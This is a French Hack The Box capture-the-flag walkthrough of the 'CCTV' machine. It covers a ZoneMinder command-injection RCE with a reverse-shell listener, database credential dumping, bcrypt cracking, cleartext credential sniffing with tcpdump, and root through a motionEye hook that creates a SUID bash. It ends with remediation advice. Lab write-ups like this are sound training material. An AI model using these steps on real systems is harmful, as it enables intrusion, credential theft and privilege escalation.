---
title: CCTV
category: Boot2Root
ctf: Hack The Box
date: 2026-04-10
summary: "ZoneMinder 1.37.63 avec identifiants par défaut, RCE via CVE-2026-30971, puis chaîne jusqu'à root via motionEye lancé en root."
tags:
  - boot2root
  - hack-the-box
  - htb
  - zoneminder
  - rce
  - command-injection
  - privilege-escalation
lang: fr
draft: false
---

## 1. Reconnaissance

Premier scan des ports et services :

```bash
nmap -sC -sV <IP>
```

Deux ports ouverts :
- **22/tcp** : SSH
- **80/tcp** : HTTP, redirige vers le domaine **cctv.htb**

![Scan nmap](./images/obsidian/cctv/CCTV-Nmap-Enum.png)

Ajouter la résolution DNS dans `/etc/hosts` :

```bash
<IP> cctv.htb
```

### Énumération web

La plateforme présente une page de connexion dédiée au staff, qui utilise **ZoneMinder** — une solution open source de vidéosurveillance (capture, analyse, enregistrement de flux).

Les identifiants par défaut de ZoneMinder (`admin/admin`) fonctionnent et donnent accès au dashboard.

Énumération de la version via l'API :

```bash
curl -X POST -d "user=admin&pass=admin" http://cctv.htb/zm/api/host/getVersion.json
```

```json
{"version":"1.37.63","apiversion":"2.0"}
```

**ZoneMinder 1.37.63**, affectée par plusieurs injections de commande OS :

- **CVE-2026-102608** (CVSS 9.0) : injection via le champ `Name` d'un moniteur à l'export d'événements (nom inséré entre guillemets simples sans `escapeshellarg()` dans `download_functions.php`). Ici, la validation stricte du champ `Name` bloque les métacaractères, donc **inexploitable en l'état**.
- **CVE-2026-30971** (CVSS 8.8) : injection via le champ `Device Path` d'un moniteur de type `Local`, non validé et interpolé dans des commandes shell (PHP/Perl). **Vecteur retenu.**
- **CVE-2026-76060** (CVSS 8.8) : injection via le paramètre `exportFile`, passé non sanitisé à `exec()`.

---

## 2. Accès initial : ZoneMinder RCE (`www-data`)

Exploitation de **CVE-2026-30971** pour un reverse shell.
PoC utilisé : https://github.com/3ch02/CVE-2026-30971-zoneminder-poc

> Configurer l'URL ZM sur `http://cctv.htb/zm` et mettre l'IP `tun0` dans la commande du PoC.

Listener :

```bash
nc -lnvp 4444
```

Déclenchement :

```bash
python poc.py
```

Shell obtenu en tant que **www-data**.

![Shell www-data](./images/obsidian/cctv/CCTV-www-data-shell.png)

Stabilisation :

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

---

## 3. Mouvement latéral : `www-data` vers `mark`

Le fichier de config ZoneMinder contient les identifiants de la base de données :

```bash
cat /etc/zm/zm.conf 2>/dev/null | grep -i "ZM_DB"
```

Creds DB : `zmuser` / `zmpass`, base `zm`.

Dump de la table des utilisateurs :

```bash
mysql -u zmuser -p'zmpass' zm -e "SELECT * FROM Users\G"
```

Trois utilisateurs : `superadmin`, `mark`, `admin`. Celui qui nous intéresse est **mark**.

![Dump des hashs](./images/obsidian/cctv/CCTV-hashdump.png)

```plaintext
Username: mark
Password: $2y$10$prZGnazejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG.
Name: mark
```

Cassage du hash bcrypt :

```bash
echo '$2y$10$prZGnazejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG.' > hash.txt
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

Mot de passe trouvé : **opensesame**

![Crack du mot de passe](./images/obsidian/cctv/cctv-mark-cracker-pass.png)

Connexion SSH :

```bash
ssh mark@cctv.htb
# Password: opensesame
```

---

## 4. Mouvement latéral : `mark` vers `sa_mark`

`ip a` révèle deux bridges Docker : **br-1b6b4b93c636** et **br-3e74116c4022**, donc des conteneurs tournent sur l'hôte.

![Interfaces réseau](./images/obsidian/cctv/cctv-network-interface.png)

Sniff du premier bridge :

```bash
tcpdump -i br-1b6b4b93c636
```

On repère une connexion **récurrente** vers le port **5000**, toujours depuis la même IP (un service automatisé qui s'authentifie en boucle).

![Anomalie au sniff](./images/obsidian/cctv/cctv-sniff-anomaly.png)

Inspection du contenu applicatif (payload complet avec `-X -s0`) :

```bash
tcpdump -i br-1b6b4b93c636 -X -s0 'tcp port 5000'
```

Les identifiants transitent **en clair** :

```
0x0030:  756e 5e7a 5553 4552 4e41 4d45 3d73 615f  un^zUSERNAME=sa_
0x0040:  6d61 726b 3b50 4153 5357 4f52 443d 5831  mark;PASSWORD=X1
0x0050:  6c39 6678 315a 6a53 3752 5a62 3b43 4d44  l9fx1ZjS7RZb;CMD
0x0060:  3d64 6973 6b2d 696e 666f                 =disk-info
```

![Identifiants capturés](./images/obsidian/cctv/cctv-sa_mark-cred.png)

Identifiants : `sa_mark` / `X1l9fx1ZjS7RZb`

```bash
ssh sa_mark@cctv.htb
# Password : X1l9fx1ZjS7RZb
```

Récupération du **user flag** dans `/home/sa_mark/user.txt`.

---

## 5. Escalade de privilèges : `sa_mark` vers `root`

### Énumération

`sudo -l` ne donne rien, et `ps` ne montre pas les process des autres comptes (hidepid activé). On énumère les services locaux :

```bash
ss -tulnp
```

Points d'intérêt (tous sur `127.0.0.1`) :
- **8765** : interface web **motionEye** (frontend de `motion`, le moteur de détection)
- **7999** : port de contrôle (webcontrol) de `motion`
- `1935` (RTMP), `8554` (RTSP), `8888`, `9081`

`/tmp/MotionEye` appartient à **root**, donc **motionEye tourne en root**. Tout ce que motionEye (et le `motion` qu'il lance) exécute se fait donc en root.

![Ports locaux](./images/obsidian/cctv/cctv-local-port.png)

### Récupération du mot de passe admin motionEye

```bash
cat /etc/motioneye/motion.conf
```

```
# @admin_username admin
# @admin_password 989c5a8ee87a0e9521ec81a79187d162109282f0
```

Le mot de passe admin est stocké en **SHA1**, et l'interface motionEye accepte ce hash directement comme secret d'authentification (pas besoin de le casser).

### Accès à l'interface via tunnel SSH

motionEye n'écoute que sur localhost, on le ramène en local avec un tunnel :

```bash
ssh -L 8765:127.0.0.1:8765 sa_mark@cctv.htb
```

Puis connexion sur `http://127.0.0.1:8765` (admin + le SHA1).

![Interface motionEye](./images/obsidian/cctv/cctv-motioneye.png)

### Injection de commande via `on_event_start`

`motion` exécute une commande à chaque détection de mouvement, via la directive `on_event_start`. Dans l'UI motionEye, le champ **« Motion Notifications » puis « Run A Command »** écrit directement dans cette directive.

> Remarque : l'API webcontrol (port 7999) refuse d'injecter ces hooks à distance (`webcontrol_parms 2`, « Bad Request »). Il faut passer par l'UI motionEye, qui écrit la config et redémarre `motion`.

Commande injectée dans « Run A Command » :

```bash
cp /bin/bash /tmp/rootbash; chmod 6755 /tmp/rootbash
```

![Injection on_event_start](./images/obsidian/cctv/cctv-cmi-oneventstart.png)

Vérification que le hook est bien écrit :

```bash
grep -i on_event /etc/motioneye/camera-1.conf
```

```
on_event_start ...relayevent.sh... start %t; cp /bin/bash /tmp/rootbash; chmod 6755 /tmp/rootbash
```

### Déclencher l'événement

`on_event_start` ne part qu'à une détection de mouvement réelle. Les réglages par défaut l'empêchaient (*Minimum Motion Frames = 20*, *Automatic Noise Detection = ON*). On rend la détection ultra-sensible dans l'UI :

- **Minimum Motion Frames** → `1`
- **Automatic Noise Detection** → **OFF**
- **Frame Change Threshold** → minimum

Apply. Le flux RTSP étant actif, un événement part en quelques secondes et la commande s'exécute **en root**.

### Root via SUID bash

```bash
ls -la /tmp/rootbash
# -rwsr-sr-x 1 root root ... /tmp/rootbash
/tmp/rootbash -p
id
# uid=1001(sa_mark) gid=1001(sa_mark) euid=0(root) egid=0(root) groups=0(root),1001(sa_mark)
```

![Shell root](./images/obsidian/cctv/cctv-rootshell.png)

---

## 6. Récapitulatif et correctifs

### Chaîne d'attaque

1. **Accès initial** : ZoneMinder 1.37.63, creds par défaut `admin/admin` → RCE (CVE-2026-30971) → `www-data`.
2. **Latéral vers mark** : creds DB dans `zm.conf` → hash bcrypt de `mark` cassé (`opensesame`).
3. **Latéral vers sa_mark** : service interne qui s'authentifie en clair sur un conteneur (port 5000), capturé au `tcpdump`.
4. **Root** : mot de passe admin motionEye (SHA1 réutilisable) → injection d'un hook `on_event_start` exécuté en root → SUID bash.

### Correctifs

- **ZoneMinder** : changer les identifiants par défaut, mettre à jour vers une version corrigée, valider ou `escapeshellarg()` tous les champs interpolés dans des commandes.
- **Secrets en clair** : ne jamais transmettre d'identifiants en clair sur le réseau (le service :5000 doit utiliser TLS et une auth sans mot de passe rejouable). Isoler le trafic inter-conteneurs.
- **Réutilisation de hash** : un SHA1 utilisable directement comme preuve d'authentification revient à stocker le mot de passe en clair ; utiliser un vrai hachage salé et une auth côté serveur.
- **motionEye en root** : faire tourner motionEye/motion sous un compte dédié non privilégié ; restreindre qui peut définir les hooks de commande.
